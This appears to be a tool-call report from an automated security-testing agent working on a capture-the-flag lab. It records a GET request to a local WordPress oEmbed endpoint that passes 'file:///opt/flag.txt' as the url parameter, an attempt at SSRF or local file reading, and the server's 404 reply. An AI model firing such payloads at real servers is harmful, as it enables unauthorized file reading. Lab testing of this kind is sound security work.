# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-11
- **Identifier**: ssrf_oembed_local_file_read
- **Call ID**: 3EMYQ1YEPCtGZo76KcURyIkvYXJ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: flag
method: GET
query-params: url=file:///opt/flag.txt&format=json
redirect-times: 0
regexp-match: flag\{|error|file://|protocol
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32798/wp-json/oembed/1.0/embed
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32798/wp-json/oembed/1.0/embed)
[info] request packet (241 bytes):
GET /wp-json/oembed/1.0/embed?url=file%3A%2F%2F%2Fopt%2Fflag.txt&format=json HTTP/1.1
Host: 127.0.0.1:32798
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32798 is open
[info] dns: 107ns, connect: 188.993µs, server: 788.896µs, total: 1.245597ms
[info] response: HTTP/1.1 404 Not Found (body size: 314)
[info] request packet [size:241] saved to /home/djx/yakit-projects/temp/http-request-1436966104.txt
[info] response packet [size:475] saved to /home/djx/yakit-projects/temp/http-response-2744728309.txt
[info] response packet (475 bytes):
HTTP/1.1 404 Not Found
Date: Thu, 28 May 2026 17:38:05 GMT
Server: Apache/2.4.67 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 314

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.01//EN" "http://www.w3.org/TR/html4/strict.dtd">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.67 (Debian) Server at 127.0.0.1 Port 32798</address>
</body></html>

[info] searching keyword pattern: flag
[info] searching regexp pattern: flag\{|error|file://|protocol
``````````

## STDERR

(empty)
